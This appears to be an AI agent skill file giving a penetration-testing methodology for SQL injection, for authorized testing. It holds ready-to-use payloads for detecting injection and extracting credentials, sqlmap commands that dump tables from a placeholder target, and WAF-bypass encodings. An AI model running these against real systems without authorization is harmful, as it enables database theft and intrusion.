---
name: sql-injection-testing
description: "Professional techniques and methodology for SQL injection testing."
metadata:
  version: "1.0.0"
  tags: [penetration-testing, red-team]
---

# SQL Injection Testing

## Overview

SQL injection is a common and dangerous web application vulnerability. This skill provides systematic SQL injection testing methods, detection techniques, and exploitation strategies.

## Testing Methods

### 1. Parameter Identification
- Identify all user input points: URL parameters, POST data, HTTP headers, cookies, etc.
- Focus on parameters such as id, search, filter, sort, etc.
- Use Burp Suite or similar tools to intercept and modify requests

### 2. Basic Detection
- Single quote test: `'` - check whether SQL errors appear
- Boolean-based blind injection: `' AND '1'='1` vs `' AND '1'='2`
- Time-based blind injection: `' AND SLEEP(5)--`
- Union query: `' UNION SELECT NULL--`

### 3. Database Identification
- MySQL: `' AND @@version LIKE '%mysql%'--`
- PostgreSQL: `' AND version() LIKE '%PostgreSQL%'--`
- MSSQL: `' AND @@version LIKE '%Microsoft%'--`
- Oracle: `' AND (SELECT banner FROM v$version WHERE rownum=1) LIKE '%Oracle%'--`

### 4. Information Extraction
- Database name: `' UNION SELECT database()--`
- Table names: `' UNION SELECT table_name FROM information_schema.tables--`
- Column names: `' UNION SELECT column_name FROM information_schema.columns WHERE table_name='users'--`
- Data extraction: `' UNION SELECT username,password FROM users--`

## Tool Usage

### sqlmap
```bash
# Basic scan
sqlmap -u "http://target.com/page?id=1"

# Specify parameter
sqlmap -u "http://target.com/page" --data="id=1" --method=POST

# Specify database type
sqlmap -u "http://target.com/page?id=1" --dbms=mysql

# List databases
sqlmap -u "http://target.com/page?id=1" --dbs

# List tables
sqlmap -u "http://target.com/page?id=1" -D database_name --tables

# Dump data
sqlmap -u "http://target.com/page?id=1" -D database_name -T users --dump
```

### Manual Testing
- Use Burp Suite's Repeater module
- Use browser developer tools
- Write Python scripts for automated testing

## Bypass Techniques

### WAF Bypass
- Encoding bypass: URL encoding, Unicode encoding, hex encoding
- Comment bypass: `/**/`, `--`, `#`
- Mixed case: `SeLeCt`, `UnIoN`
- Whitespace replacement: `/**/`, `+`, `%09` (Tab), `%0A` (newline)

### Examples
```
Original: ' UNION SELECT NULL--
Bypass 1: '/**/UNION/**/SELECT/**/NULL--
Bypass 2: '%55nion%20select%20null--
Bypass 3: '/*!UNION*//*!SELECT*/null--
```

## Verification and Reporting

### Verification Steps
1. Confirm that SQL statements can be executed
2. Extract database information for verification
3. Assess the scope of impact (data leakage, privilege escalation, etc.)
4. Record a complete POC (request/response)

### Reporting Key Points
- Vulnerability location and parameter
- Affected data and systems
- Complete exploitation steps
- Remediation recommendations (parameterized queries, input validation, etc.)

## Notes

- Perform only in authorized testing environments
- Avoid damaging production data
- Use dangerous operations such as DROP and DELETE with caution
- Record all testing steps for reproducibility
